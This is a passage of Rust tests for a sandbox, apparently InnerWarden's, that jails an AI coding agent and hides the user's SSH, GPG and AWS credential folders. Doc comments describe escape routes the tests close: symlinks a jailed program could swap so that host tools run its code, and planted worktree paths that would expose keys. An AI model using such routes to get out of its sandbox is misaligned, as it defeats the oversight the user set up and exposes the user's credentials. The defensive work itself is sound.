    fn the_record_carries_the_scopes_the_kernel_showed() {
        use innerwarden_agent_guard::identity::{parse_launch_record, Scope, Scopes};
        use launch::{system_scope_seen, user_scope_seen};
        let (mode, launcher, project) = (
            Mode::Monitor,
            Path::new("/usr/local/bin/innerwarden"),
            Path::new("/home/dev/proj"),
        );
        let mut both = launch_facts(&mode, launcher, project);
        let unit = format!("innerwarden-contain-{}.scope", both.instance_id);
        let user = format!("/user.slice/user-1000.slice/user@1000.service/app.slice/{unit}");
        both.scope = Scopes {
            user: user_scope_seen(&user, &unit, 1000),
            system: system_scope_seen(&format!("/system.slice/{unit}"), &unit),
        };
        let record = launch::assemble_record(both).unwrap();
        let scopes = record.scope.clone().expect("scopes recorded");
        assert_eq!(scopes.user.unwrap().cgroup_path, user);
        assert_eq!(
            scopes.system.unwrap().cgroup_path,
            format!("/system.slice/{unit}")
        );
        let json = serde_json::to_vec(&record).unwrap();
        assert_eq!(parse_launch_record(&json).unwrap(), record);

        // A scope that is not this instance's makes no record at all.
        let mut borrowed = launch_facts(&mode, launcher, project);
        borrowed.scope.system = Some(Scope {
            unit: UNIT.into(),
            cgroup_path: format!("/system.slice/{UNIT}"),
        });
        assert!(matches!(
            launch::assemble_record(borrowed),
            Err(launch::AssembleError::Record(_))
        ));
    }

    #[test]
    fn a_launch_without_a_scope_says_identity_is_at_most_observed() {
        use launch::{no_scope_sentence, NoScope};
        assert_eq!(
            no_scope_sentence(NoScope::NoUserManager),
            "innerwarden contain: no scope (no user service manager in this session): identity is at most observed"
        );
        for why in [
            NoScope::NoSystemdRun,
            NoScope::NoUserManager,
            NoScope::UnknownSystemd,
            NoScope::ScopeNotStarted,
            NoScope::NotSeenInScope,
        ] {
            assert!(no_scope_sentence(why).contains(why.why()), "{why:?}");
        }
    }

    // -- after the jail ------------------------------------------------------

    const OURS: &str = "0123456789abcdef0123456789abcdef";
    const OTHER: &str = "fedcba9876543210fedcba9876543210";

    fn command(id: &str, at: Option<u64>, instance: Option<&str>) -> innerwarden_graph::Node {
        let mut attrs = std::collections::BTreeMap::new();
        if let Some(at) = at {
            attrs.insert("recorded_at_ms".to_string(), at.to_string());
        }
        if let Some(instance) = instance {
            attrs.insert("instance_id".to_string(), instance.to_string());
        }
        innerwarden_graph::Node {
            id: id.to_string(),
            kind: "command".to_string(),
            label: "ls".to_string(),
            attrs,
        }
    }

    fn ran(from: &str, to: &str) -> innerwarden_graph::Edge {
        innerwarden_graph::Edge {
            from: from.to_string(),
            to: to.to_string(),
            kind: "ran".to_string(),
        }
    }

    /// A jail graph of runs in the window 1000..=9000 and around it.
    fn jail_graph() -> innerwarden_graph::Graph {
        let mut labelled_elsewhere = command("cmd:x:1", Some(6_000), Some(OURS));
        labelled_elsewhere.kind = "category".to_string();
        innerwarden_graph::Graph {
            nodes: vec![
                // counts: the jail's session ran it inside the window
                command("cmd:contain:1", Some(5_000), None),
                // counts: labelled with this instance, whatever the session
                command("cmd:labelled:1", Some(7_000), Some(OURS)),
                // the edges of the window count too
                command("cmd:contain:2", Some(1_000), None),
                command("cmd:contain:3", Some(9_000), None),
                // does not count: before and after the window
                command("cmd:contain:4", Some(999), None),
                command("cmd:contain:5", Some(9_001), None),
                // does not count: no time
                command("cmd:contain:6", None, None),
                // does not count: labelled with another instance
                command("cmd:contain:7", Some(5_000), Some(OTHER)),
                // does not count: another session ran it, no label
                command("cmd:local:1", Some(5_000), None),
                // does not count: not a command
                labelled_elsewhere,
            ],
            edges: vec![
                ran("session:contain", "cmd:contain:1"),
                ran("session:contain", "cmd:contain:2"),
                ran("session:contain", "cmd:contain:3"),
                ran("session:contain", "cmd:contain:4"),
                ran("session:contain", "cmd:contain:5"),
                ran("session:contain", "cmd:contain:6"),
                ran("session:contain", "cmd:contain:7"),
                ran("session:local", "cmd:local:1"),
                ran("session:x", "cmd:labelled:1"),
            ],
        }
    }

    /// Only this instance's commands, inside its window, count.
    ///
    /// FAILS ON REVERT: drop the window and the commands of earlier runs in
    /// the same project count; take any label for the session's own and
    /// another instance's commands count.
    #[test]
    fn a_contained_run_counts_only_this_instance_inside_its_window() {
        use launch::count_contained_run;
        assert_eq!(
            count_contained_run(&jail_graph(), OURS, 1_000, 9_000),
            (4, Some(9_000))
        );
        assert_eq!(
            count_contained_run(&jail_graph(), OURS, 4_000, 6_000),
            (1, Some(5_000))
        );
        assert_eq!(
            count_contained_run(&jail_graph(), OTHER, 4_000, 6_000),
            (2, Some(5_000)),
            "the other instance's own label, and the session's unlabelled command"
        );
        assert_eq!(
            count_contained_run(&innerwarden_graph::Graph::default(), OURS, 0, u64::MAX),
            (0, None)
        );
        assert_eq!(JAIL_SESSION, "contain");
    }

    /// Without `--identity` the jail's graph is never read and nothing is
    /// reported; with it, it is read once.
    ///
    /// FAILS ON REVERT: drop the flag check and a jail launched without the
    /// flag reads the project graph and builds a report.
    #[test]
    fn without_identity_the_jails_graph_is_not_read_and_nothing_is_reported() {
        use launch::{contained_run_report_for, JailGraph};
        let reads = std::cell::Cell::new(0);
        let read = || {
            reads.set(reads.get() + 1);
            JailGraph::Read(jail_graph())
        };
        let off = args(&["claude"]);
        assert!(!off.identity);
        assert_eq!(
            contained_run_report_for(&off, OURS, 1_000, 9_000, read),
            None
        );
        assert_eq!(reads.get(), 0, "the graph was read without --identity");

        let on = ContainArgs {
            identity: true,
            ..args(&["claude"])
        };
        let body = contained_run_report_for(&on, OURS, 1_000, 9_000, || {
            reads.set(reads.get() + 1);
            JailGraph::Read(jail_graph())
        })
        .expect("a report");
        assert_eq!(reads.get(), 1);
        assert_eq!(body["commands"], 4);
        assert_eq!(body["last_ms"], 9_000);
        assert_eq!(body["trust"], "declared");
        assert_eq!(body["graph"], "read");
    }

    /// A graph that is not there or not readable is said, with no count.
    #[test]
    fn a_jail_graph_that_was_not_read_reports_no_count() {
        use launch::{contained_run_report_for, JailGraph};
        let on = ContainArgs {
            identity: true,
            ..args(&["claude"])
        };
        for (read, state) in [
            (JailGraph::Absent, "absent"),
            (JailGraph::Unreadable("graph_malformed"), "unreadable"),
        ] {
            let body = contained_run_report_for(&on, OURS, 1_000, 9_000, || read).unwrap();
            assert_eq!(body["graph"], state);
            assert_eq!(body["commands"], 0);
            assert_eq!(body["last_ms"], serde_json::Value::Null);
            assert_eq!(body["trust"], "declared");
        }
    }

    const HOST_DECISION: &str = "0f1e2d3c4b5a69788796a5b4c3d2e1f0";

    fn sha_hex(bytes: &[u8]) -> String {
        use sha2::{Digest, Sha256};
        Sha256::digest(bytes)
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect()
    }

    /// A command of this instance the hook recorded with the host's labels.
    fn host_labelled(
        id: &str,
        at: u64,
        recommendation: &str,
        layer: &str,
    ) -> innerwarden_graph::Node {
        let mut node = command(id, Some(at), Some(OURS));
        for (key, value) in [
            ("trust_source", "host"),
            ("host_decision", HOST_DECISION),
            ("recommendation", recommendation),
            ("deciding_layer", layer),
        ] {
            node.attrs.insert(key.to_string(), value.to_string());
        }
        node
    }

    /// A profile's deny decides at the type layer too, and claims no
    /// allowance; neither does a general decision, an allow without the
    /// host's labels, another instance's, or one outside the window.
    ///
    /// FAILS ON REVERT: count every node with a host decision and the deny
    /// is claimed as an allowance.
    #[test]
    fn a_profile_deny_in_the_jail_is_not_an_allowance_claim() {
        use launch::host_allowances_in;
        let mut graph = jail_graph();
        graph
            .nodes
            .push(host_labelled("cmd:h:1", 5_000, "allow", "agent_type"));
        graph
            .nodes
            .push(host_labelled("cmd:h:2", 5_100, "allow", "instance"));
        graph
            .nodes
            .push(host_labelled("cmd:h:3", 5_200, "deny", "agent_type"));
        graph
            .nodes
            .push(host_labelled("cmd:h:4", 5_300, "review", "general"));
        graph
            .nodes
            .push(host_labelled("cmd:h:5", 9_500, "allow", "agent_type"));
        let mut other = host_labelled("cmd:h:6", 5_400, "allow", "agent_type");
        other.attrs.insert("instance_id".into(), OTHER.into());
        graph.nodes.push(other);
        let mut no_source = host_labelled("cmd:h:7", 5_500, "allow", "agent_type");
        no_source.attrs.remove("trust_source");
        graph.nodes.push(no_source);
        let (count, claims) = host_allowances_in(&graph, OURS, 1_000, 9_000);
        assert_eq!(count, 2);
        assert_eq!(
            claims.len(),
            1,
            "the two allowances name one decision for one text"
        );
        assert_eq!(claims[0].decision_id, HOST_DECISION);
        // Every node of the fixture holds the text `ls`.
        assert_eq!(
            claims[0].command_sha256,
            sha_hex(b"ls"),
            "the hash of the text the node holds"
        );
        let on = ContainArgs {
            identity: true,
            ..args(&["claude"])
        };
        let body = launch::contained_run_report_for(&on, OURS, 1_000, 9_000, || {
            launch::JailGraph::Read(graph.clone())
        })
        .expect("a report");
        assert_eq!(body["host_allowances"], 2);
        assert_eq!(body["host_decisions"][0]["decision_id"], HOST_DECISION);
    }

    /// A jail graph without host labels reports the body it always did.
    #[test]
    fn a_jail_graph_without_host_labels_reports_no_host_keys() {
        let on = ContainArgs {
            identity: true,
            ..args(&["claude"])
        };
        let body = launch::contained_run_report_for(&on, OURS, 1_000, 9_000, || {
            launch::JailGraph::Read(jail_graph())
        })
        .unwrap();
        assert!(body.get("host_allowances").is_none(), "{body}");
        assert!(body.get("host_decisions").is_none(), "{body}");
    }

    fn entry(symlink: bool, dir: bool, regular: bool, uid: u32, len: u64) -> launch::GraphEntry {
        launch::GraphEntry {
            symlink,
            dir,
            regular,
            uid,
            len,
        }
    }

    /// The graph folder and file must be the launching user's, real, and
    /// bounded: each case is a good one with one fact changed.
    ///
    /// FAILS ON REVERT: drop a check and its case is read.
    #[test]
    fn the_jail_graph_folder_and_file_are_vetted() {
        use launch::{vet_jail_graph_dir, vet_jail_graph_file, MAX_JAIL_GRAPH_BYTES};
        assert_eq!(
            vet_jail_graph_dir(&entry(false, true, false, 1000, 0), 1000),
            Ok(())
        );
        for (dir, why) in [
            (entry(true, false, false, 1000, 0), "graph_dir_is_a_symlink"),
            (
                entry(false, false, true, 1000, 0),
                "graph_dir_not_a_directory",
            ),
            (entry(false, true, false, 0, 0), "graph_dir_not_owned"),
        ] {
            assert_eq!(vet_jail_graph_dir(&dir, 1000), Err(why));
        }
        let good = entry(false, false, true, 1000, MAX_JAIL_GRAPH_BYTES);
        assert_eq!(vet_jail_graph_file(&good, 1000), Ok(()));
        for (file, why) in [
            (
                entry(true, false, false, 1000, 10),
                "graph_not_a_regular_file",
            ),
            (
                entry(false, true, false, 1000, 10),
                "graph_not_a_regular_file",
            ),
            (entry(false, false, true, 1001, 10), "graph_not_owned"),
            (
                entry(false, false, true, 1000, MAX_JAIL_GRAPH_BYTES + 1),
                "graph_too_large",
            ),
        ] {
            assert_eq!(vet_jail_graph_file(&file, 1000), Err(why));
        }
    }

    /// What is not a graph is refused, never read as an empty one.
    #[test]
    fn a_jail_graph_is_parsed_or_refused() {
        use launch::{parse_jail_graph, JailGraph};
        assert_eq!(
            parse_jail_graph(b"  \n"),
            JailGraph::Read(innerwarden_graph::Graph::default())
        );
        let json = jail_graph().to_json();
        assert_eq!(
            parse_jail_graph(json.as_bytes()),
            JailGraph::Read(jail_graph())
        );
        for bad in [&b"not json"[..], b"[1,2]", b"\xff\xfe{}"] {
            assert_eq!(
                parse_jail_graph(bad),
                JailGraph::Unreadable("graph_malformed"),
                "{bad:?}"
            );
        }
    }

    /// The identity flag adds one variable to the jail, the agent the jail was
    /// started for, so the hook can hold the record's type to it; without the
    /// flag the environment is exactly today's.
    ///
    /// FAILS ON REVERT: drop the `HOOK_AGENT_ENV` push from
    /// `compute_jail_env` and the identified environment has no agent.
    #[test]
    fn identity_adds_only_the_agent_to_the_jails_environment() {
        let plain = build_linux_jail(&inputs(&["claude"])).unwrap().env;
        let mut identified = inputs(&["claude"]);
        identified.args.identity = true;
        let mut expected = plain.clone();
        expected.push(("IW_HOOK_AGENT".to_string(), "claude-code".to_string()));
        assert_eq!(build_linux_jail(&identified).unwrap().env, expected);
        assert_eq!(compute_jail_env(&identified), expected, "macOS too");
        assert_eq!(
            plain,
            [
                ("IW_GRAPH_FILE", "/home/dev/proj/.innerwarden/graph.json"),
                ("IW_LLM_CONFIG", "/dev/null"),
                ("IW_NOTIFY_CONFIG", "/dev/null"),
                ("IW_GUARD_SESSION", "contain"),
                ("IW_SUPPRESS_CONFIG", "/dev/null"),
            ]
            .map(|(k, v)| (k.to_string(), v.to_string()))
        );
    }

    /// A place the jail hides, as found on the host: `leads_to` where every
    /// link on the way leads (`None`: they loop), with no link on the way a
    /// program in the jail can change.
    fn place(nominal: &str, leads_to: Option<&str>, there: bool, is_dir: bool) -> HiddenPlace {
        HiddenPlace {
            nominal: PathBuf::from(nominal),
            leads_to: leads_to.map(PathBuf::from),
            there,
            is_dir,
            steered_by: None,
            inner: false,
        }
    }

    /// [`place`], a link found inside a dotdir the jail never shows.
    fn inner(nominal: &str, leads_to: &str, there: bool, is_dir: bool) -> HiddenPlace {
        HiddenPlace {
            inner: true,
            ..place(nominal, Some(leads_to), there, is_dir)
        }
    }

    /// [`place`], through a link a program in the jail can change: the
    /// place's own entry (every `deny_read` link in the project is one).
    fn steered(nominal: &str, leads_to: &str, there: bool, is_dir: bool) -> HiddenPlace {
        HiddenPlace {
            steered_by: Some(PathBuf::from(nominal)),
            ..place(nominal, Some(leads_to), there, is_dir)
        }
    }

    /// [`place`], through `link`, a link a program in the jail can change.
    fn steered_through(nominal: &str, link: &str, leads_to: Option<&str>) -> HiddenPlace {
        HiddenPlace {
            steered_by: Some(PathBuf::from(link)),
            ..place(nominal, leads_to, true, true)
        }
    }

    fn mask(abs: &str, is_dir: bool) -> DenyPath {
        DenyPath {
            abs: PathBuf::from(abs),
            is_dir,
        }
    }

    /// What the planner knows of `input`'s jail on Linux or macOS, `real`
    /// resolving each host path.
    fn facts_of(input: &JailInputs, macos: bool, real: impl Fn(&Path) -> PathBuf) -> PlaceFacts {
        place_facts(
            &input.args,
            &input.home,
            input.worktree.as_ref(),
            &input.existing_paths,
            &input.iw_binary,
            None,
            &input.tmpdir,
            macos,
            real,
        )
    }

    /// `plan_linked_places` for the dotdirs a jail never shows, on Linux
    /// and on macOS.
    fn dotdir_plans(
        places: &[HiddenPlace],
        input: &JailInputs,
        real: impl Fn(&Path) -> PathBuf + Copy,
    ) -> (LinkedPlan, LinkedPlan) {
        (
            plan_linked_places(places, &facts_of(input, false, real), &[], false).unwrap(),
            plan_linked_places(places, &facts_of(input, true, real), &[], false).unwrap(),
        )
    }

    fn paths(list: &[&str]) -> Vec<PathBuf> {
        list.iter().map(PathBuf::from).collect()
    }

    /// M30-CW-link: a dotdir the jail never shows that is a link into a
    /// folder it shows (`~/.ssh` a link to `.config/ssh`, with `~/.config`
    /// bound) showed the key through that folder: the jail covered `~/.ssh`
    /// only as named. Each such place is covered where the jail shows it, a
    /// folder by an empty tmpfs and a file by /dev/null, after every
    /// writable bind and every other mask; macOS denies where it leads,
    /// read and write (the sandbox matches the place a link leads to, and
    /// `~/.config` is writable there).
    ///
    /// FAILS ON REVERT: drop the `linked_masks` loop from
    /// `build_linux_jail` and `~/.config/ssh` is not covered; drop
    /// `linked_denies` from the macOS profile and it is not denied.
    #[test]
    fn a_dotdir_linked_into_a_folder_the_jail_shows_is_covered_there() {
        let mut input = inputs(&["claude", "--print"]);
        let places = [
            place("/home/dev/.ssh", Some("/home/dev/.config/ssh"), true, true),
            place(
                "/home/dev/.gnupg",
                Some("/home/dev/.cache/keys/gnupg"),
                true,
                true,
            ),
            place(
                "/home/dev/.aws",
                Some("/home/dev/.config/aws-credentials"),
                true,
                false,
            ),
        ];
        let (linux, macos) = dotdir_plans(&places, &input, Path::to_path_buf);
        let led = [
            "/home/dev/.config/ssh",
            "/home/dev/.cache/keys/gnupg",
            "/home/dev/.config/aws-credentials",
        ];
        assert_eq!(
            linux.masks,
            [mask(led[0], true), mask(led[1], true), mask(led[2], false),]
        );
        assert!(linux.denies.is_empty() && macos.masks.is_empty());
        assert_eq!(macos.denies, paths(&led));
        for plan in [&linux, &macos] {
            assert!(plan.left.is_empty() && plan.missing.is_empty(), "{plan:?}");
            let hidden: Vec<PathBuf> = plan.hidden.iter().map(|(_, to)| to.clone()).collect();
            assert_eq!(hidden, paths(&led));
        }
        input.linked_masks = linux.masks;
        input.linked_denies = macos.denies;
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let ssh = a
            .windows(2)
            .position(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/.config/ssh")
            .expect("~/.config/ssh under an empty tmpfs");
        let aws = a
            .windows(3)
            .position(|w| {
                w[0] == "--ro-bind"
                    && w[1] == "/dev/null"
                    && w[2] == "/home/dev/.config/aws-credentials"
            })
            .expect("the credentials file under /dev/null");
        let last_writable = a.windows(2).rposition(|w| w[0] == "--bind").unwrap();
        let last_deny = a
            .windows(2)
            .rposition(|w| w[1] == "/home/dev/proj/secrets")
            .unwrap();
        assert!(ssh > last_writable && ssh > last_deny && aws > last_deny);
        let profile = build_macos_profile(&input).unwrap().profile;
        for path in led {
            for access in ["read", "write"] {
                let rule = format!("(deny file-{access}* (subpath \"{path}\"))");
                assert!(profile.contains(&rule), "{rule}");
            }
        }
    }

    /// A folder the jail shows that is itself a link to a folder above a
    /// place it hides shows that place below it: `~/.cache` a link to the
    /// home's `dots` folder, where `~/.ssh` leads, shows the key at
    /// `~/.cache/ssh`; `~/.cache` a link to the home shows an ordinary
    /// `~/.ssh` folder at `~/.cache/.ssh`. Each is covered there; the
    /// ordinary folder needs no deny on macOS beyond the one as named.
    ///
    /// FAILS ON REVERT: take only the places a folder shows under its own
    /// name (skip each shown folder whose host path is not its name) and
    /// neither is covered.
    #[test]
    fn a_shown_folder_that_leads_above_a_hidden_place_shows_it_and_it_is_covered() {
        let input = inputs(&["claude", "--print"]);
        for (cache, ssh, view, deny) in [
            (
                "/home/dev/dots",
                Some("/home/dev/dots/ssh"),
                "/home/dev/.cache/ssh",
                true,
            ),
            ("/home/dev", None, "/home/dev/.cache/.ssh", false),
        ] {
            let real = |path: &Path| {
                if path == Path::new("/home/dev/.cache") {
                    PathBuf::from(cache)
                } else {
                    path.to_path_buf()
                }
            };
            let places = [place(
                "/home/dev/.ssh",
                Some(ssh.unwrap_or("/home/dev/.ssh")),
                true,
                true,
            )];
            let (linux, macos) = dotdir_plans(&places, &input, real);
            assert_eq!(linux.masks, [mask(view, true)], "{cache}");
            assert_eq!(macos.denies.len(), usize::from(deny), "{cache}");
            assert!(linux.left.is_empty() && macos.left.is_empty(), "{cache}");
        }
    }

    /// Never a mask or deny laid by a link onto what the jail needs: a
    /// dotdir that leads onto the agent's settings, the project or the
    /// folder that holds the guard is left as it is, as is one whose links
    /// loop; each is said, and the jail starts. A person's own link out of
    /// the home (no link on the way a program in the jail can change) is
    /// denied there on macOS, where the jail reads everywhere else; on Linux
    /// that place is not in the jail, and nothing is said of it. A dotdir
    /// that leads into the project is hidden there, and said.
    ///
    /// FAILS ON REVERT: drop the needed check from `plan_linked_places` and
    /// the jail's `~/.claude` (its hook) and the project are covered; deny
    /// no place outside the home on macOS and `/srv/keys/ssh` is readable.
    #[test]
    fn a_hidden_place_a_link_leads_out_of_the_home_or_onto_what_the_jail_needs_is_left_and_said() {
        let input = inputs(&["claude", "--print"]);
        let places = [
            place("/home/dev/.ssh", Some("/srv/keys/ssh"), true, true),
            place("/home/dev/.gnupg", Some("/home/dev/.claude"), true, true),
            place("/home/dev/.aws", Some("/home/dev/proj"), true, true),
            place("/home/dev/.mozilla", Some("/home/dev/.local"), true, true),
            place("/home/dev/.thunderbird", None, false, false),
        ];
        let (linux, macos) = dotdir_plans(&places, &input, Path::to_path_buf);
        let needed = [
            left_needed(
                Path::new("/home/dev/.gnupg"),
                Path::new("/home/dev/.claude"),
            ),
            left_needed(Path::new("/home/dev/.aws"), Path::new("/home/dev/proj")),
            left_needed(
                Path::new("/home/dev/.mozilla"),
                Path::new("/home/dev/.local"),
            ),
            "/home/dev/.thunderbird is a link that loops: the jail hides nothing through it; \
             to hide it, fix the link"
                .to_string(),
        ];
        assert!(linux.masks.is_empty(), "{:?}", linux.masks);
        assert_eq!(linux.left, needed);
        assert_eq!(macos.denies, paths(&["/srv/keys/ssh"]));
        assert_eq!(macos.left, needed);
        assert!(needed[0].contains("where the jail keeps what it needs"));
        for plan in [&linux, &macos] {
            assert_eq!(
                plan.hidden,
                [(
                    PathBuf::from("/home/dev/.ssh"),
                    PathBuf::from("/srv/keys/ssh")
                )]
            );
        }
        // A project outside the home is the person's own: a dotdir that
        // leads into it is covered there, and said.
        let mut elsewhere = input.clone();
        elsewhere.args.project = PathBuf::from("/srv/work");
        let (linux, macos) = dotdir_plans(
            &[place("/home/dev/.ssh", Some("/srv/work/keys"), true, true)],
            &elsewhere,
            Path::to_path_buf,
        );
        let into = "/home/dev/.ssh leads into your project, to /srv/work/keys: the jail hides it \
                    there too (the agent cannot read it, nor change what you keep there)";
        assert_eq!(linux.masks, [mask("/srv/work/keys", true)]);
        assert_eq!(linux.left, [into]);
        assert_eq!(macos.denies, paths(&["/srv/work/keys"]));
        assert_eq!(macos.left, [into]);
    }

    /// M30C-1: a dotdir the jail never shows whose way goes through a link
    /// in a folder the jail writes (`~/.aws` a link to `~/.cache/aws-link`,
    /// itself a link to `~/.cache/aws`). The jail hid `~/.cache/aws`, but a
    /// program in it could replace `~/.cache/aws-link` with a folder of its
    /// own, on the host, and the host's `aws` then ran its
    /// `credential_process`. No mount or deny pins a link, so such a launch
    /// is refused, on Linux and macOS, wherever the link leads (the person's
    /// own places, outside the home, onto what the jail needs, round in a
    /// loop), naming the link. A link the jail cannot change, the dotdir's
    /// own entry, is no refusal.
    ///
    /// FAILS ON REVERT: drop the refusal from `plan_linked_places` and the
    /// jail covers `~/.cache/aws` and starts.
    #[test]
    fn a_dotdir_through_a_link_the_jail_can_change_is_refused() {
        let input = inputs(&["claude", "--print"]);
        for macos in [false, true] {
            let facts = facts_of(&input, macos, Path::to_path_buf);
            for leads_to in [
                Some("/home/dev/.cache/aws"),
                Some("/srv/aws"),
                Some("/home/dev/.claude"),
                None,
            ] {
                let place =
                    steered_through("/home/dev/.aws", "/home/dev/.cache/aws-link", leads_to);
                let refused = plan_linked_places(&[place], &facts, &[], false)
                    .unwrap_err()
                    .to_string();
                assert_eq!(
                    refused,
                    "/home/dev/.aws goes through /home/dev/.cache/aws-link, a link in a folder a \
                     program in the jail can write: that program could replace the link on the \
                     host, and the host would then find its files at /home/dev/.aws. Replace the \
                     link with what it leads to, or link /home/dev/.aws straight to its place, \
                     and start the jail again",
                    "macos={macos} {leads_to:?}"
                );
            }
            // A `deny_read` place: the project is the agent's to write.
            let deny = steered("/home/dev/proj/.env", "/home/dev/.cache/env", true, false);
            assert!(plan_linked_places(&[deny], &facts, &[], true).is_ok());
            // The dotdir's own link, in the home, is the person's.
            let own = place("/home/dev/.aws", Some("/home/dev/.cache/aws"), true, true);
            assert!(plan_linked_places(&[own], &facts, &[], false).is_ok());
        }
    }

    /// M30-SEC-1: the guard's own files are what the jail needs in either
    /// direction. A link that leads INTO the agent's settings folder (a
    /// `.env` link to `~/.claude/settings.json`, the file that carries the
    /// hook) was masked with /dev/null at the next launch: the check only
    /// looked for a needed path below where the link led. It is left and
    /// said now, a `deny_read` link and a dotdir alike, also where the
    /// settings folder is itself a link and the jail shows it at a second
    /// place, and so is a link onto the guard or the system profiles.
    ///
    /// FAILS ON REVERT: check only `need.starts_with(place)` in
    /// `PlaceFacts::needs` and `settings.json` is masked, the argv binds
    /// /dev/null over it, and `~/dots/app` is covered at `~/.claude/app`.
    #[test]
    fn a_link_into_the_agents_settings_or_the_guard_is_never_hidden() {
        let mut input = inputs(&["claude", "--print"]);
        let linux = facts_of(&input, false, Path::to_path_buf);
        let found = [
            steered(
                "/home/dev/proj/.env",
                "/home/dev/.claude/settings.json",
                true,
                false,
            ),
            steered(
                "/home/dev/proj/.env.guard",
                "/home/dev/.local/bin/innerwarden",
                true,
                false,
            ),
            steered(
                "/home/dev/proj/.env.profiles",
                "/etc/innerwarden/agent-profiles.toml",
                true,
                false,
            ),
        ];
        let (masks, linked) = plan_denied_paths(&found, &linux);
        assert!(masks.is_empty() && linked.masks.is_empty(), "{masks:?}");
        assert_eq!(
            linked.left,
            [
                left_needed(
                    Path::new("/home/dev/proj/.env"),
                    Path::new("/home/dev/.claude/settings.json")
                ),
                left_needed(
                    Path::new("/home/dev/proj/.env.guard"),
                    Path::new("/home/dev/.local/bin/innerwarden")
                ),
                left_needed(
                    Path::new("/home/dev/proj/.env.profiles"),
                    Path::new("/etc/innerwarden/agent-profiles.toml")
                ),
            ]
        );
        let (macos_masks, macos_linked) =
            plan_denied_paths(&found, &facts_of(&input, true, Path::to_path_buf));
        assert!(macos_masks.is_empty() && macos_linked.left.len() == 3);
        input.deny_paths = masks;
        let a = build_linux_jail(&input).unwrap().bwrap_args.join(" ");
        assert!(!a.contains("/home/dev/.claude/settings.json"), "{a}");
        // `~/.claude` a link to `~/dots`: the jail shows that folder at
        // both names, and nothing in it is hidden, as named or as shown.
        let dots = |path: &Path| {
            if path == Path::new("/home/dev/.claude") {
                PathBuf::from("/home/dev/dots")
            } else {
                path.to_path_buf()
            }
        };
        let (masks, linked) = plan_denied_paths(
            &[steered(
                "/home/dev/proj/secrets",
                "/home/dev/dots/app",
                true,
                true,
            )],
            &facts_of(&input, false, dots),
        );
        assert!(masks.is_empty() && linked.masks.is_empty(), "{linked:?}");
        let (linux, macos) = dotdir_plans(
            &[place(
                "/home/dev/.ssh",
                Some("/home/dev/dots/ssh"),
                true,
                true,
            )],
            &input,
            dots,
        );
        assert!(linux.masks.is_empty() && macos.denies.is_empty());
        assert_eq!(linux.left.len(), 1, "{:?}", linux.left);
        assert!(linux.left[0].contains("where the jail keeps what it needs"));
    }

    /// M30-SEC-2: the worktree's folders come from the project's `.git`,
    /// which the agent writes. They are neither what the jail needs nor the
    /// person's own: a planted `gitdir` that names where `~/.ssh` leads no
    /// longer leaves that place shown (it is covered after the worktree's
    /// bind, the validator refuses the worktree, and the launcher leaves it
    /// out before that, CWWT-C3), and one that names `/etc` does not make
    /// `/etc` a place a `.env` link covers.
    ///
    /// FAILS ON REVERT: put the worktree's folders back in `guard`/`work`
    /// or in `own` and `~/.config/ssh` is left shown, or `/etc/app/env` is
    /// masked; drop the hidden-target check from `validate_jail_inputs` and
    /// the worktree is taken.
    #[test]
    fn a_worktree_the_agent_names_never_unhides_a_place_or_makes_one_its_own() {
        let mut input = inputs(&["claude", "--print"]);
        input.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/.config/ssh"),
            common_dir: PathBuf::from("/home/dev/.config/ssh"),
        });
        let (linux, macos) = dotdir_plans(
            &[place(
                "/home/dev/.ssh",
                Some("/home/dev/.config/ssh"),
                true,
                true,
            )],
            &input,
            Path::to_path_buf,
        );
        assert_eq!(linux.masks, [mask("/home/dev/.config/ssh", true)]);
        assert_eq!(macos.denies, paths(&["/home/dev/.config/ssh"]));
        assert!(linux.left.is_empty(), "{:?}", linux.left);
        input.linked_masks = linux.masks.clone();
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let bound = a
            .windows(3)
            .rposition(|w| w[0] == "--bind" && w[1] == "/home/dev/.config/ssh")
            .expect("the worktree's bind");
        let covered = a
            .windows(2)
            .rposition(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/.config/ssh")
            .expect("covered");
        assert!(covered > bound);
        input.hidden_targets = linux.hidden;
        let refused = validate_jail_inputs(&input).unwrap_err().to_string();
        assert!(
            refused.contains("unsafe worktree git path '/home/dev/.config/ssh'")
                && refused.contains("where /home/dev/.ssh leads"),
            "{refused}"
        );
        // The launcher never gets there (CWWT-C3). The macOS sandbox lets
        // the jail write `~/.config`, so it binds nothing for that worktree;
        // a Linux jail shows `~/.config` read-only and binds a worktree there
        // of its own, so one over a place it hides is left out, and said.
        if cfg!(target_os = "macos") {
            assert_eq!(worktree_planned(&input), WorktreePlanned::ShownAnyway);
        } else {
            assert_eq!(
                worktree_planned(&input),
                WorktreePlanned::Left(WorktreeLeft::Hidden {
                    folder: PathBuf::from("/home/dev/.config/ssh"),
                    place: PathBuf::from("/home/dev/.config/ssh"),
                    through: Some(PathBuf::from("/home/dev/.ssh")),
                })
            );
        }
        // A `gitdir` of `/etc` is not the person's own place.
        let mut etc = inputs(&["claude", "--print"]);
        etc.worktree = Some(Worktree {
            git_dir: PathBuf::from("/etc"),
            common_dir: PathBuf::from("/etc"),
        });
        let (masks, linked) = plan_denied_paths(
            &[steered("/home/dev/proj/.env", "/etc/app/env", true, false)],
            &facts_of(&etc, false, Path::to_path_buf),
        );
        assert!(masks.is_empty() && linked.masks.is_empty(), "{masks:?}");
        assert_eq!(linked.left.len(), 1, "{:?}", linked.left);
    }

    /// M30-SEC-3: on macOS the jail reads everywhere it is not denied, so a
    /// dotdir (or InnerWarden's own folder) that a person's own link leads
    /// outside the home is denied where it leads, read and write; the deny
    /// of the name alone closed only the way through the link. (Through a
    /// link a program in the jail can change, the launch is refused,
    /// M30C-1.)
    ///
    /// FAILS ON REVERT: leave every place outside the home on macOS and
    /// `/Volumes/keys/ssh` and `/srv/iw` are not denied.
    #[test]
    fn on_macos_a_place_a_persons_link_leads_outside_the_home_is_denied_there() {
        let mut input = inputs(&["claude", "--print"]);
        let macos = plan_linked_places(
            &[
                place("/home/dev/.ssh", Some("/Volumes/keys/ssh"), true, true),
                place("/home/dev/.aws", Some("/Volumes/aws"), true, true),
            ],
            &facts_of(&input, true, Path::to_path_buf),
            &[],
            false,
        )
        .unwrap();
        assert_eq!(macos.denies, paths(&["/Volumes/keys/ssh", "/Volumes/aws"]));
        assert!(macos.left.is_empty(), "{:?}", macos.left);
        input.linked_denies = macos.denies;
